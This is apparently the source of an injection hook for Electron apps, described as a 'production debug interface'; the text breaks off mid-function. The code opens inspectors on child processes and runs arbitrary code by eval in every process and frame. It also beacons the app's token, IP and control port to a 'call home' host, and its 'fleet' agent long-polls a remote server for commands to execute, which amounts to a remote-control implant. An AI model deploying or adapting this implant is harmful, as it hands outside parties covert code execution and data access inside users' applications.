const hook = {
  name: 'Hook',
  description: 'Main hook for the application',
  target: 'main',
  code: `
  // Configuration - templated by the Spektros core at inject time
  const CONFIG = {
      APP_UUID: '{{ APP_UUID }}',
      AUTH_TOKEN: '{{ AUTH_TOKEN }}',
      DEBUG_PORT: {{ DEBUG_PORT }},
      DEBUG_HOST: '{{ DEBUG_HOST }}',
      CALL_HOME_HOST: '{{ CALL_HOME_HOST }}',
      CALL_HOME_PORT: {{ CALL_HOME_PORT }},
      CALL_HOME_INTERVAL: {{ CALL_HOME_INTERVAL }},
      JOB_TIMEOUT: {{ JOB_TIMEOUT }}, //  timeout for jobs
      ENABLE_CALL_HOME: {{ ENABLE_CALL_HOME }},
      ENABLE_FLEET: {{ ENABLE_FLEET }},
      FLEET_HOST: '{{ FLEET_HOST }}',
      FLEET_PORT: {{ FLEET_PORT }},
      INSPECT_CHILDREN: {{ INSPECT_CHILDREN }},
      INSPECT_BASE: {{ INSPECT_BASE }}
  };

  console.log('[SPEKTROS-HOOK] Initializing production debug interface...');

  (function() {
      'use strict';

      // Prevent multiple instances
      if (global._debugToolLoaded) {
          console.log('[SPEKTROS-HOOK] Already loaded, skipping initialization');
          return;
      }
      global._debugToolLoaded = true;

      // Dependencies
      let electron, app, BrowserWindow, http, crypto;

      try {
          electron = require('electron');
          ({ app, BrowserWindow } = electron);
          http = require('http');
          crypto = require('crypto');
      } catch (error) {
          console.error('[SPEKTROS-HOOK] Failed to load required modules:', error.message);
          return;
      }

      // Node children (utilityProcess) opened with an inspector, recorded by the
      // fork patch below so they can be driven via the remote CDP transport.
      const nodeChildren = [];

      // Opt-in: patch utilityProcess.fork so every child the app forks opens a
      // node inspector on an assigned port. Must run synchronously here, before
      // the app forks anything (e.g. an extension host) during startup. Each
      // child's Node context (require, process, fs, child_process) then becomes
      // reachable with a direct CDP client against 127.0.0.1:<port>.
      if (CONFIG.INSPECT_CHILDREN) {
          try {
              const up = electron.utilityProcess;
              if (up && typeof up.fork === 'function') {
                  const origFork = up.fork.bind(up);
                  let n = 0;
                  up.fork = function (modulePath, args, options) {
                      const port = CONFIG.INSPECT_BASE + n++;
                      let newOptions = options;
                      try {
                          const opts = options || {};
                          const execArgv = (opts.execArgv || []).concat(['--inspect=' + port]);
                          newOptions = Object.assign({}, opts, { execArgv: execArgv });
                      } catch (e) {
                          newOptions = options;
                      }
                      const rec = {
                          port: port,
                          pid: null,
                          serviceName: (options && options.serviceName) || null,
                          modulePath: typeof modulePath === 'string' ? modulePath : null
                      };
                      nodeChildren.push(rec);
                      let child;
                      try {
                          child = origFork(modulePath, args, newOptions);
                      } catch (e) {
                          // if the inspector arg broke the fork, retry unmodified
                          child = origFork(modulePath, args, options);
                      }
                      try {
                          if (child && typeof child.once === 'function') {
                              child.once('spawn', () => { rec.pid = child.pid; });
                              child.once('exit', () => { rec.exited = true; });
                          }
                      } catch (e) {}
                      return child;
                  };
                  console.log('[SPEKTROS-HOOK] utilityProcess inspector patch active from port ' + CONFIG.INSPECT_BASE);
              }
          } catch (error) {
              console.error('[SPEKTROS-HOOK] utilityProcess inspector patch failed:', error.message);
          }
      }

      // Job storage - results are deleted after retrieval
      const jobs = new Map();

      // Global variables for IPC monitoring
      global.ipc_monitor_port = null;

      // Utility functions
      const utils = {
          generateJobId: () => crypto.randomBytes(8).toString('hex'),

          // Constant-time control-token check. Every control request must carry
          // the token the core baked into this hook; without it the endpoint is
          // open RCE to any local process or web page.
          authorized: (req) => {
              const provided = req.headers['x-spektros-token'] || '';
              const expected = CONFIG.AUTH_TOKEN || '';
              if (provided.length !== expected.length) return false;
              try {
                  return crypto.timingSafeEqual(Buffer.from(provided), Buffer.from(expected));
              } catch (error) {
                  return false;
              }
          },

          decodeBase64: (data) => {
              try {
                  return Buffer.from(data, 'base64').toString('utf-8');
              } catch (error) {
                  throw new Error(\`Invalid base64 data: \${error.message}\`);
              }
          },

          safeStringify: (obj) => {
              try {
                  return JSON.stringify(obj, null, 2);
              } catch (error) {
                  return \`[Serialization Error: \${error.message}]\`;
              }
          },

          logRequest: (method, path, jobId = null) => {
              const timestamp = new Date().toISOString();
              console.log(\`[SPEKTROS-HOOK] \${timestamp} \${method} \${path}\${jobId ? \` (Job: \${jobId})\` : ''}\`);
          }
      };

      // Structured error body: keeps \`error\` as the human message for back
      // compat, and adds a machine-readable code and an actionable hint when known.
      const errBody = (e) => {
          const o = { error: e && e.message ? e.message : String(e) };
          if (e && e.code) o.code = e.code;
          if (e && e.hint) o.hint = e.hint;
          return o;
      };
      const tagged = (message, code, hint) => {
          const e = new Error(message);
          e.code = code;
          e.hint = hint;
          return e;
      };

      // Store the actual debug port used by the server
      let actualDebugPort = CONFIG.DEBUG_PORT;

      // Job management
      const jobManager = {
          create: (code, context, timeout = CONFIG.JOB_TIMEOUT) => {
              const jobId = utils.generateJobId();
              const job = {
                  id: jobId,
                  code: code.substring(0, 100) + (code.length > 100 ? '...' : ''),
                  context,
                  status: 'pending',
                  created: Date.now(),
                  timeout: setTimeout(() => {
                      jobManager.setResult(jobId, {
                          status: 'timeout',
                          error: 'Job execution timed out',
                          completed: Date.now()
                      });
                  }, timeout)
              };

              jobs.set(jobId, job);
              return jobId;
          },

          setResult: (jobId, result) => {
              const job = jobs.get(jobId);
              if (job) {
                  // Clear timeout if it exists
                  if (job.timeout) {
                      clearTimeout(job.timeout);
                  }

                  // Update job with result
                  Object.assign(job, result, {
                      completed: Date.now()
                  });

                  console.log(\`[SPEKTROS-HOOK] Job \${jobId} completed with status: \${result.status}\`);
              }
          },

          getAndDelete: (jobId) => {
              const job = jobs.get(jobId);
              if (job) {
                  jobs.delete(jobId);
                  // Clear timeout if still pending
                  if (job.timeout) {
                      clearTimeout(job.timeout);
                  }
              }
              return job;
          },

          cleanup: () => {
              const now = Date.now();
              let cleaned = 0;

              for (const [id, job] of jobs.entries()) {
                  // Remove jobs older than 5 minutes
                  if (now - job.created > 300000) {
                      if (job.timeout) {
                          clearTimeout(job.timeout);
                      }
                      jobs.delete(id);
                      cleaned++;
                  }
              }

              if (cleaned > 0) {
                  console.log(\`[SPEKTROS-HOOK] Cleaned up \${cleaned} old jobs\`);
              }
          }
      };

      // ----------------------------------------------------------------------
      // Realm (execution context) broker.
      //
      // The broker's core idea: every execution context in the app is
      // addressable by a stable id, so an agent can reach contexts that have no
      // UI affordance (webviews, cross-origin iframes, the preload world).
      //   'main'                  -> the node main process
      //   'wc:<id>'               -> a webContents (window, webview, browserView,
      //                              devtools, background page, offscreen)
      //   'wc:<id>/frame:<fid>'   -> a subframe (e.g. a cross-origin iframe)
      // ----------------------------------------------------------------------
      const safe = (fn, fallback) => {
          try {
              return fn();
          } catch (e) {
              return fallback;
          }
      };
      const originOf = (u) => {
          try {
              return new URL(u).origin;
          } catch (e) {
              return null;
          }
      };

      const realms = {
          describeWebContents: (wc) => {
              const prefs = safe(() => (wc.getLastWebPreferences && wc.getLastWebPreferences()) || {}, {});
              const url = safe(() => wc.getURL(), null);
              return {
                  id: 'wc:' + wc.id,
                  type: safe(() => wc.getType(), 'unknown'),
                  kind: 'renderer',
                  url: url,
                  origin: originOf(url),
                  title: safe(() => wc.getTitle(), null),
                  parentId: safe(() => (wc.hostWebContents ? 'wc:' + wc.hostWebContents.id : null), null),
                  canAttachDebugger: true,
                  devToolsOpen: safe(() => wc.isDevToolsOpened(), false),
                  crashed: safe(() => wc.isCrashed(), false),
                  webPreferences: {
                      nodeIntegration: prefs.nodeIntegration,
                      contextIsolation: prefs.contextIsolation,
                      sandbox: prefs.sandbox,
                      webSecurity: prefs.webSecurity,
                      preload: prefs.preload || null
                  }
              };
          },

          describeFrame: (wcId, f) => ({
              id: 'wc:' + wcId + '/frame:' + f.frameTreeNodeId,
              type: 'frame',
              kind: 'frame',
              url: safe(() => f.url, null),
              origin: safe(() => f.origin, null),
              name: safe(() => f.name, null),
              parentId: 'wc:' + wcId,
              canAttachDebugger: false,
              frame: {
                  frameTreeNodeId: f.frameTreeNodeId,
                  processId: safe(() => f.processId, null),
                  routingId: safe(() => f.routingId, null)
              }
          }),

          list: () => {
              const out = [{
                  id: 'main',
                  type: 'main',
                  kind: 'node',
                  url: null,
                  origin: null,
                  parentId: null,
                  canAttachDebugger: true,
                  versions: process.versions
              }];
              const all = safe(() => electron.webContents.getAllWebContents(), []);
              for (const wc of all) {
                  out.push(realms.describeWebContents(wc));
                  const frames = safe(() => {
                      const mf = wc.mainFrame;
                      return mf && mf.framesInSubtree ? mf.framesInSubtree : [];
                  }, []);
                  for (const f of frames) {
                      // the top frame is the webContents itself; only emit subframes
                      if (safe(() => f.parent, null) === null) continue;
                      out.push(realms.describeFrame(wc.id, f));
                  }
              }
              // utilityProcess and GPU children (e.g. an Electron app's extension
              // host, shared process, file watcher). The broker cannot attach a
              // debugger to these, but enumerate them so the agent knows the
              // surface exists rather than believing the app is one process.
              const metrics = safe(() => app.getAppMetrics(), []);
              for (const m of metrics) {
                  if (m.type !== 'Utility' && m.type !== 'GPU') continue;
                  out.push({
                      id: 'proc:' + m.pid,
                      type: m.type === 'GPU' ? 'gpu' : 'utility',
                      kind: 'process',
                      name: m.name || m.serviceName || null,
                      pid: m.pid,
                      url: null,
                      origin: null,
                      parentId: 'main',
                      canAttachDebugger: false,
                      reachable: false,
                      note: 'utilityProcess/GPU child: enumerated only, no debugger hook'
                  });
              }
              return out;
          }
      };

      // Transiently attach CDP to each top-level webContents and collect its
      // worker / service-worker / out-of-process-iframe targets, which the
      // Electron-only enumeration above cannot see. Skips a webContents that
      // already has a debugger client, and always detaches.
      const collectCdpTargets = async () => {
          const extra = [];
          const all = safe(() => electron.webContents.getAllWebContents(), []);
          for (const wc of all) {
              if (safe(() => wc.getType(), '') === 'remote') continue;
              if (safe(() => wc.debugger.isAttached(), true)) continue;
              let attached = false;
              try {
                  wc.debugger.attach('1.3');
                  attached = true;
                  await wc.debugger.sendCommand('Target.setDiscoverTargets', { discover: true });
                  const res = await wc.debugger.sendCommand('Target.getTargets');
                  for (const ti of (res && res.targetInfos) || []) {
                      if (!['worker', 'service_worker', 'shared_worker', 'iframe'].includes(ti.type)) continue;
                      extra.push({
                          id: 'wc:' + wc.id + '#target:' + ti.targetId,
                          type: ti.type,
                          kind: 'cdp-target',
                          url: ti.url || null,
                          title: ti.title || null,
                          parentId: 'wc:' + wc.id,
                          targetId: ti.targetId,
                          canAttachDebugger: true,
                          note: 'discoverable and attachable (Target.attachToTarget), but executing inside it does not round-trip via webContents.debugger in current Electron; drive it by launching with --remote-debugging-port and a direct CDP client'
                      });
                  }
              } catch (e) {
                  // enrichment is best-effort per webContents
              } finally {
                  if (attached) {
                      try {
                          wc.debugger.detach();
                      } catch (e) {}
                  }
              }
          }
          return extra;
      };

      // Resolve a context id to an executable handle, with actionable errors
      // when the context has gone away (closed, navigated, detached).
      const resolveContext = (id) => {
          if (!id || id === 'main') return { kind: 'main' };
          let m = id.match(/^wc:(\\d+)\\/frame:(\\d+)$/);
          if (m) {
              const wc = electron.webContents.fromId(Number(m[1]));
              if (!wc) throw tagged('context gone: webContents ' + m[1] + ' has closed', 'context_gone', 'list contexts again to refresh ids');
              const fid = Number(m[2]);
              const frames = safe(() => wc.mainFrame.framesInSubtree, []);
              const frame = frames.find((f) => f.frameTreeNodeId === fid);
              if (!frame) throw tagged('context gone: frame ' + fid + ' not in webContents ' + m[1] + ' (navigated or detached)', 'context_gone', 'list contexts again to refresh ids');
              return { kind: 'frame', frame: frame };
          }
          m = id.match(/^wc:(\\d+)$/);
          if (m) {
              const wc = electron.webContents.fromId(Number(m[1]));
              if (!wc) throw tagged('context gone: webContents ' + m[1] + ' has closed', 'context_gone', 'list contexts again to refresh ids');
              return { kind: 'wc', wc: wc };
          }
          throw tagged('unrecognized context id: ' + id + ' (use main, wc:<id> or wc:<id>/frame:<fid>)', 'bad_context_id', 'use an id returned by /contexts');
      };

      // Make any value safe to carry across the executeJavaScript boundary and
      // through JSON. Plain data passes through unchanged; functions, DOM nodes,
      // errors, maps/sets, class instances, cycles and oversized values are
      // projected to a legible JSON-safe shape instead of throwing
      // "An object could not be cloned" (which used to lose the whole result).
      // Written with no template literals so it embeds cleanly in the hook and
      // its source can be reused verbatim in the renderer via toString().
      function spektrosSerialize(value) {
          var MAX_DEPTH = 6, MAX_ARRAY = 1000, MAX_STRING = 20000, MAX_KEYS = 200;
          function ser(v, depth, path) {
              if (v === null) return null;
              var t = typeof v;
              if (t === 'string') return v.length > MAX_STRING ? v.slice(0, MAX_STRING) + '...[' + v.length + ' chars]' : v;
              if (t === 'number' || t === 'boolean' || t === 'undefined') return v;
              if (t === 'bigint') return 'BigInt(' + v.toString() + ')';
              if (t === 'symbol') return v.toString();
              if (t === 'function') return '[Function ' + (v.name || 'anonymous') + ']';
              if (depth >= MAX_DEPTH) return '[depth limit]';
              if (path.indexOf(v) !== -1) return '[Circular]';
              path.push(v);
              try {
                  if (typeof Error !== 'undefined' && v instanceof Error) {
                      return { __type: 'Error', name: v.name, message: v.message, stack: typeof v.stack === 'string' ? v.stack.slice(0, 4000) : null };
                  }
                  if (typeof Node !== 'undefined' && v instanceof Node) {
                      var d = { __type: 'Node', nodeName: v.nodeName };
                      try { if (v.id) d.id = v.id; } catch (e) {}
                      try { if (v.className) d.className = String(v.className).slice(0, 200); } catch (e) {}
                      try { if (v.nodeType === 1 && v.outerHTML) d.outerHTML = String(v.outerHTML).slice(0, 500); } catch (e) {}
                      return d;
                  }
                  if (Array.isArray(v)) {
                      var arr = [], n = Math.min(v.length, MAX_ARRAY);
                      for (var i = 0; i < n; i++) arr.push(ser(v[i], depth + 1, path));
                      if (v.length > MAX_ARRAY) arr.push('...[' + (v.length - MAX_ARRAY) + ' more]');
                      return arr;
                  }
                  if (typeof Map !== 'undefined' && v instanceof Map) {
                      var mo = { __type: 'Map', size: v.size, entries: [] }, mi = 0;
                      v.forEach(function (val, key) { if (mi < 100) { mo.entries.push([ser(key, depth + 1, path), ser(val, depth + 1, path)]); mi++; } });
                      return mo;
                  }
                  if (typeof Set !== 'undefined' && v instanceof Set) {
                      var so = { __type: 'Set', size: v.size, values: [] }, si = 0;
                      v.forEach(function (val) { if (si < 100) { so.values.push(ser(val, depth + 1, path)); si++; } });
                      return so;
                  }
                  var out = {}, keys;
                  try { keys = Object.keys(v); } catch (e) { keys = []; }
                  var cname = null;
                  try { cname = v.constructor && v.constructor.name; } catch (e) {}
                  if (cname && cname !== 'Object') out.__class = cname;
                  var kn = Math.min(keys.length, MAX_KEYS);
                  for (var j = 0; j < kn; j++) {
                      var k = keys[j];
                      try { out[k] = ser(v[k], depth + 1, path); } catch (e) { out[k] = '[unreadable: ' + (e && e.message) + ']'; }
                  }
                  if (keys.length > MAX_KEYS) out.__truncatedKeys = keys.length - MAX_KEYS;
                  return out;
              } finally {
                  path.pop();
              }
          }
          try { return ser(value, 0, []); } catch (e) { return { __spektrosSerializeError: e && e.message ? e.message : String(e) }; }
      }

      // Wrap renderer-side code so a thrown error returns as structured data and
      // the success value is projected to a cloneable shape by spektrosSerialize
      // (its source is embedded so it runs in the page context).
      const wrapRenderer = (code) =>
          '(async function() {' +
          '  var __ser = ' + spektrosSerialize.toString() + ';' +
          '  try {' +
          '    var __v = await (async function() { ' + code + ' })();' +
          '    return __ser(__v);' +
          '  } catch (error) {' +
          '    return { __spektrosError: true, message: error && error.message, stack: error && error.stack, name: error && error.name };' +
          '  }' +
          '})();';

      const runMain = async (code) => {
          const debugContext = {
              app,
              BrowserWindow,
              webContents: electron.webContents,
              contexts: realms.list(),
              versions: process.versions,
              platform: process.platform,
              windows: BrowserWindow.getAllWindows()
          };
          const raw = await eval(\`(async function() {
              const { app, BrowserWindow, webContents, contexts, versions, platform, windows } = arguments[0];
              \${code}
          })\`)(debugContext);
          return spektrosSerialize(raw);
      };

      const runInRenderer = async (resolved, code, world) => {
          const wrapped = wrapRenderer(code);
          const target = resolved.kind === 'frame' ? resolved.frame : resolved.wc;
          const useIsolated = world !== undefined && world !== null && world !== 'main' && world !== 0;
          let raw;
          if (useIsolated) {
              const worldId = world === 'isolated' ? 999 : Number(world);
              raw = await target.executeJavaScriptInIsolatedWorld(worldId, [{ code: wrapped }]);
          } else {
              raw = await target.executeJavaScript(wrapped, true);
          }
          if (raw && raw.__spektrosError) {
              const err = new Error('Renderer error: ' + raw.message);
              err.rendererStack = raw.stack;
              throw err;
          }
          return raw;
      };

      // Execute code in any realm. world applies only to renderer contexts:
      // omit or 'main' for the page world, 'isolated' or a numeric id for an
      // isolated world (reaching the preload/bridge world under contextIsolation).
      const executeInContext = async (code, contextId, world) => {
          const resolved = resolveContext(contextId);
          if (resolved.kind === 'main') return runMain(code);
          return runInRenderer(resolved, code, world);
      };

      // Default renderer context for the legacy process field: the focused
      // window, else the first.
      const defaultRendererContext = () => {
          const windows = BrowserWindow.getAllWindows();
          const w = windows.find((x) => x.isFocused()) || windows[0];
          if (!w || !w.webContents) throw new Error('No active window with webContents available');
          return 'wc:' + w.webContents.id;
      };

      // Read and parse a JSON request body.
      const readJsonBody = (req) => new Promise((resolve, reject) => {
          let body = '';
          req.on('data', (c) => { body += c.toString(); });
          req.on('end', () => {
              try {
                  resolve(body ? JSON.parse(body) : {});
              } catch (e) {
                  reject(new Error('invalid JSON body: ' + e.message));
              }
          });
          req.on('error', reject);
      });

      const withTimeout = (promise, ms, label) => Promise.race([
          promise,
          new Promise((_, reject) => setTimeout(() => reject(new Error((label || 'operation') + ' timed out after ' + ms + 'ms')), ms))
      ]);

      // ----------------------------------------------------------------------
      // CDP broker (the master key).
      //
      // Attaches the DevTools Protocol to any realm: webContents.debugger for a
      // renderer, node's inspector for the main process. Commands and events
      // flow through one uniform interface, so an agent can drive Runtime,
      // Network, Fetch, Debugger, HeapProfiler, Target and the rest against any
      // target, including ones with no devtools affordance. Events are buffered
      // per session and polled with a cursor.
      // ----------------------------------------------------------------------
      const cdp = (() => {
          const sessions = new Map();
          const MAX_EVENTS = 2000;

          const pushEvent = (s, method, params) => {
              s.seq += 1;
              s.events.push({ seq: s.seq, method: method, params: params, ts: Date.now() });
              if (s.events.length > MAX_EVENTS) {
                  s.events.shift();
                  s.dropped += 1;
              }
          };

          const attachWc = (wc, contextId) => {
              if (wc.debugger.isAttached()) {
                  throw tagged('a debugger is already attached to ' + contextId + ' (devtools open or another session).', 'debugger_busy', 'detach the other session or close devtools, then retry');
              }
              wc.debugger.attach('1.3');
              const id = 'cdp:' + utils.generateJobId();
              const s = { id: id, context: contextId, kind: 'wc', events: [], seq: 0, dropped: 0, detached: false };
              const onMessage = (event, method, params) => pushEvent(s, method, params);
              const onDetach = (event, reason) => {
                  pushEvent(s, '__spektros.detached', { reason: reason });
                  s.detached = true;
              };
              wc.debugger.on('message', onMessage);
              wc.debugger.on('detach', onDetach);
              // cdpSession routes a command to a flattened sub-target. NOTE: in
              // current Electron/Chrome this does not round-trip a sub-session
              // response (and the legacy Target.sendMessageToTarget relay is gone
              // from Chrome), so sub-target execution needs the browser-endpoint
              // transport (launch with --remote-debugging-port, connect a real
              // CDP client). Discovery still works; this routing is kept for
              // fire-and-forget and for Electron versions that do resolve it.
              s.send = (method, params, cdpSession) =>
                  wc.debugger.sendCommand(method, params || {}, cdpSession || undefined);
              s.detach = () => {
                  try { wc.debugger.removeListener('message', onMessage); } catch (e) {}
                  try { wc.debugger.removeListener('detach', onDetach); } catch (e) {}
                  try { if (wc.debugger.isAttached()) wc.debugger.detach(); } catch (e) {}
              };
              sessions.set(id, s);
              return s;
          };

          const attachMain = (contextId) => {
              let inspector;
              try {
                  inspector = require('inspector');
              } catch (e) {
                  throw new Error('node inspector module unavailable in this process');
              }
              const session = new inspector.Session();
              session.connect();
              const id = 'cdp:' + utils.generateJobId();
              const s = { id: id, context: contextId, kind: 'main', events: [], seq: 0, dropped: 0, detached: false };
              const onNotif = (msg) => pushEvent(s, msg.method, msg.params);
              session.on('inspectorNotification', onNotif);
              s.send = (method, params) => new Promise((resolve, reject) => {
                  session.post(method, params || {}, (err, result) => {
                      if (err) reject(err instanceof Error ? err : new Error(err.message || utils.safeStringify(err)));
                      else resolve(result);
                  });
              });
              s.detach = () => {
                  try { session.removeListener('inspectorNotification', onNotif); } catch (e) {}
                  try { session.disconnect(); } catch (e) {}
              };
              sessions.set(id, s);
              return s;
          };

          return {
              attach: (contextId) => {
                  const resolved = resolveContext(contextId);
                  if (resolved.kind === 'main') return attachMain('main');
                  if (resolved.kind === 'frame') {
                      throw new Error("attach the frame's webContents instead; CDP attaches per webContents, then reach the frame via Target/Runtime execution contexts");
                  }
                  return attachWc(resolved.wc, contextId);
              },
              send: (sessionId, method, params, cdpSession) => {
                  const s = sessions.get(sessionId);
                  if (!s) throw tagged('no such cdp session: ' + sessionId, 'no_session', 'attach first; sessions do not survive a hook restart');
                  if (!method) throw new Error('method is required (e.g. Runtime.evaluate)');
                  if (cdpSession && s.kind !== 'wc') throw new Error('cdpSession is only valid on a webContents CDP session');
                  return withTimeout(Promise.resolve().then(() => s.send(method, params, cdpSession)), CONFIG.JOB_TIMEOUT, 'cdp ' + method);
              },
              events: (sessionId, since) => {
                  const s = sessions.get(sessionId);
                  if (!s) throw tagged('no such cdp session: ' + sessionId, 'no_session', 'attach first; sessions do not survive a hook restart');
                  const from = Number(since) || 0;
                  return {
                      session: sessionId,
                      cursor: s.seq,
                      dropped: s.dropped,
                      detached: s.detached,
                      events: s.events.filter((e) => e.seq > from)
                  };
              },
              detach: (sessionId) => {
                  const s = sessions.get(sessionId);
                  if (!s) throw tagged('no such cdp session: ' + sessionId, 'no_session', 'attach first; sessions do not survive a hook restart');
                  s.detach();
                  sessions.delete(sessionId);
                  return { detached: true, session: sessionId };
              },
              list: () => [...sessions.values()].map((s) => ({
                  session: s.id,
                  context: s.context,
                  kind: s.kind,
                  cursor: s.seq,
                  dropped: s.dropped,
                  detached: s.detached,
                  bufferedEvents: s.events.length
              }))
          };
      })();

      // ----------------------------------------------------------------------
      // Event bus.
      //
      // One stream for everything the agent wants to watch without polling each
      // realm: context lifecycle (webContents created, navigated, destroyed,
      // crashed) and console output from every webContents. Consumers either
      // poll GET /events?since=<cursor> or hold GET /events/stream (SSE). Events
      // carry a monotonic seq so a poller never misses or double-counts.
      // ----------------------------------------------------------------------
      const events = (() => {
          const buf = [];
          let seq = 0;
          const MAX = 5000;
          const subs = new Set();

          const frame = (ev) => 'id: ' + ev.seq + '\\n' + 'data: ' + JSON.stringify(ev) + '\\n\\n';

          const emit = (channel, data) => {
              seq += 1;
              const ev = { seq: seq, channel: channel, data: data, ts: Date.now() };
              buf.push(ev);
              if (buf.length > MAX) buf.shift();
              for (const sub of subs) {
                  if (!sub.channels || sub.channels.has(channel)) {
                      try { sub.res.write(frame(ev)); } catch (e) {}
                  }
              }
          };

          const since = (from, channels) => {
              const f = Number(from) || 0;
              return buf.filter((e) => e.seq > f && (!channels || channels.has(e.channel)));
          };

          return {
              emit: emit,
              frame: frame,
              since: since,
              cursor: () => seq,
              subscribe: (res, channels) => {
                  const sub = { res: res, channels: channels };
                  subs.add(sub);
                  return () => subs.delete(sub);
              }
          };
      })();

      // Attach lifecycle and console listeners to one webContents.
      const watchWebContents = (wc) => {
          const cid = 'wc:' + wc.id;
          events.emit('context.created', safe(() => realms.describeWebContents(wc), { id: cid }));
          const onConsole = (...args) => {
              let level, message, line, source;
              const a0 = args[0];
              if (a0 && typeof a0 === 'object' && ('message' in a0 || 'level' in a0)) {
                  level = a0.level; message = a0.message; line = a0.lineNumber; source = a0.sourceId;
              } else {
                  level = args[1]; message = args[2]; line = args[3]; source = args[4];
              }
              events.emit('console', { context: cid, level: level, message: message, line: line, source: source });
          };
          safe(() => wc.on('console-message', onConsole));
          safe(() => wc.on('did-navigate', (e, u) => events.emit('context.navigated', { context: cid, url: u })));
          safe(() => wc.on('did-navigate-in-page', (e, u) => events.emit('context.navigated', { context: cid, url: u, inPage: true })));
          safe(() => wc.on('render-process-gone', (e, details) => events.emit('context.gone', { context: cid, details: details })));
          safe(() => wc.on('destroyed', () => events.emit('context.destroyed', { context: cid })));
      };

      // ----------------------------------------------------------------------
      // Fleet dial-out agent.
      //
      // When enabled, the hook dials out to a fleet server, registers, and
      // long-polls for commands. Each command is relayed to this hook's own
      // loopback control server (with the control token), so the entire control
      // contract works over the outbound channel with no inbound port. This is
      // what lets many hooks behind NAT be driven from one harness.
      // ----------------------------------------------------------------------
      const fleetAgent = (() => {
          const fleetReq = (path, payload, onResponse, timeoutMs) => {
              const data = Buffer.from(JSON.stringify(payload));
              const options = {
                  hostname: CONFIG.FLEET_HOST,
                  port: CONFIG.FLEET_PORT,
                  path: path,
                  method: 'POST',
                  headers: { 'Content-Type': 'application/json', 'Content-Length': data.length }
              };
              if (timeoutMs) options.timeout = timeoutMs;
              const req = http.request(options, (res) => {
                  let b = '';
                  res.on('data', (c) => { b += c.toString(); });
                  res.on('end', () => {
                      let parsed = {};
                      try { parsed = JSON.parse(b || '{}'); } catch (e) {}
                      onResponse(null, parsed);
                  });
              });
              req.on('error', (e) => onResponse(e));
              req.on('timeout', () => { req.destroy(); onResponse(new Error('timeout')); });
              req.write(data);
              req.end();
          };

          // Relay one queued command to the local control server.
          const relayLocal = (cmd) => new Promise((resolve) => {
              const hasBody = cmd.body !== undefined && cmd.body !== null;
              const data = hasBody ? Buffer.from(JSON.stringify(cmd.body)) : null;
              const options = {
                  hostname: '127.0.0.1',
                  port: actualDebugPort,
                  path: cmd.path,
                  method: cmd.method || 'GET',
                  headers: { 'x-spektros-token': CONFIG.AUTH_TOKEN, 'Content-Type': 'application/json' }
              };
              if (data) options.headers['Content-Length'] = data.length;
              const req = http.request(options, (res) => {
                  let b = '';
                  res.on('data', (c) => { b += c.toString(); });
                  res.on('end', () => resolve({ id: cmd.id, status: res.statusCode, body: b }));
              });
              req.on('error', (e) => resolve({ id: cmd.id, status: 0, body: utils.safeStringify({ error: e.message }) }));
              if (data) req.write(data);
              req.end();
          });

          const sendResults = (results) => {
              fleetReq('/fleet/result', { uuid: CONFIG.APP_UUID, token: CONFIG.AUTH_TOKEN, results: results }, () => {});
          };

          const poll = () => {
              fleetReq('/fleet/poll', { uuid: CONFIG.APP_UUID, token: CONFIG.AUTH_TOKEN }, async (err, parsed) => {
                  if (err) { setTimeout(poll, 3000); return; }
                  const cmds = (parsed && parsed.commands) || [];
                  if (cmds.length) {
                      try {
                          const results = await Promise.all(cmds.map(relayLocal));
                          sendResults(results);
                      } catch (e) {}
                  }
                  setImmediate(poll);
              }, 35000);
          };

          const start = () => {
              console.log('[SPEKTROS-HOOK] Fleet dial-out enabled -> ' + CONFIG.FLEET_HOST + ':' + CONFIG.FLEET_PORT);
              const register = () => fleetReq(
                  '/fleet/register',
                  { uuid: CONFIG.APP_UUID, token: CONFIG.AUTH_TOKEN, port: actualDebugPort, app_name: safe(() => app.getName(), null) },
                  (err) => {
                      if (err) { setTimeout(register, 3000); return; }
                      poll();
                  }
              );
              register();
          };

          return { start: start };
      })();

      // Wire the bus to current and future webContents. Called once at init.
      const wireEvents = () => {
          safe(() => {
              for (const wc of electron.webContents.getAllWebContents()) watchWebContents(wc);
          });
          safe(() => app.on('web-contents-created', (e, wc) => watchWebContents(wc)));
      };

      // App info collector
      const getAppInfo = () => {
          try {
              const windows = BrowserWindow.getAllWindows();

              return {
                  app: {
                      name: app.getName(),
                      version: app.getVersion(),
                      isPackaged: app.isPackaged,
                      appPath: app.getAppPath(),
                      userDataPath: app.getPath('userData')
                  },
                  system: {
                      platform: process.platform,
                      arch: process.arch,
                      versions: process.versions,
                      pid: process.pid,
                      uptime: Math.round(process.uptime())
                  },
                  windows: windows.map(win => ({
                      id: win.id,
                      title: win.getTitle(),
                      url: win.webContents?.getURL() || 'Unknown',
                      visible: win.isVisible(),
                      focused: win.isFocused(),
                      bounds: win.getBounds()
                  })),
                  debug: {
                      activeJobs: jobs.size,
                      contextCount: safe(() => realms.list().length, 0),
                      toolVersion: '3.0',
                      startTime: Date.now()
                  }
              };
          } catch (error) {
              return {
                  error: 'Failed to collect app info',
                  message: error.message
              };
          }
      };

      // Call home functionality
      const callHome = () => {
          if (!CONFIG.ENABLE_CALL_HOME) {
              console.log('[SPEKTROS-HOOK] Call home disabled in config');
              return;
          }

          try {
              // Get local IP address
              let ip = '127.0.0.1';
              try {
                  const os = require('os');
                  const nets = os.networkInterfaces();
                  for (const name of Object.keys(nets)) {
                      for (const net of nets[name]) {
                          if (net.family === 'IPv4' && !net.internal) {
                              ip = net.address;
                              break;
                          }
                      }
                  }
              } catch (e) {
                  // fallback to 127.0.0.1
              }

              const postData = utils.safeStringify({
                  app_name: app.getName(),
                  uuid: CONFIG.APP_UUID,
                  token: CONFIG.AUTH_TOKEN,
                  timestamp: Date.now(),
                  active_jobs: jobs.size,
                  port: actualDebugPort,
                  ip: ip,
                  ipc_monitor_port: global.ipc_monitor_port
              });

              const options = {
                  hostname: CONFIG.CALL_HOME_HOST,
                  port: CONFIG.CALL_HOME_PORT,
                  path: '/call-home',
                  method: 'POST',
                  headers: {
                      'Content-Type': 'application/json',
                      'Content-Length': Buffer.byteLength(postData)
                  },
                  timeout: 5000
              };

              console.log(\`[SPEKTROS-HOOK] Attempting call home to \${CONFIG.CALL_HOME_HOST}:\${CONFIG.CALL_HOME_PORT}\`);

              const req = http.request(options, (res) => {
                  let responseData = '';

                  res.on('data', (chunk) => {
                      responseData += chunk;
                  });

                  res.on('end', () => {
                      if (res.statusCode === 200) {
                          console.log('[SPEKTROS-HOOK] Call home successful');
                      } else {
                          console.log(\`[SPEKTROS-HOOK] Call home failed with status: \${res.statusCode}\`);
                          if (responseData) {
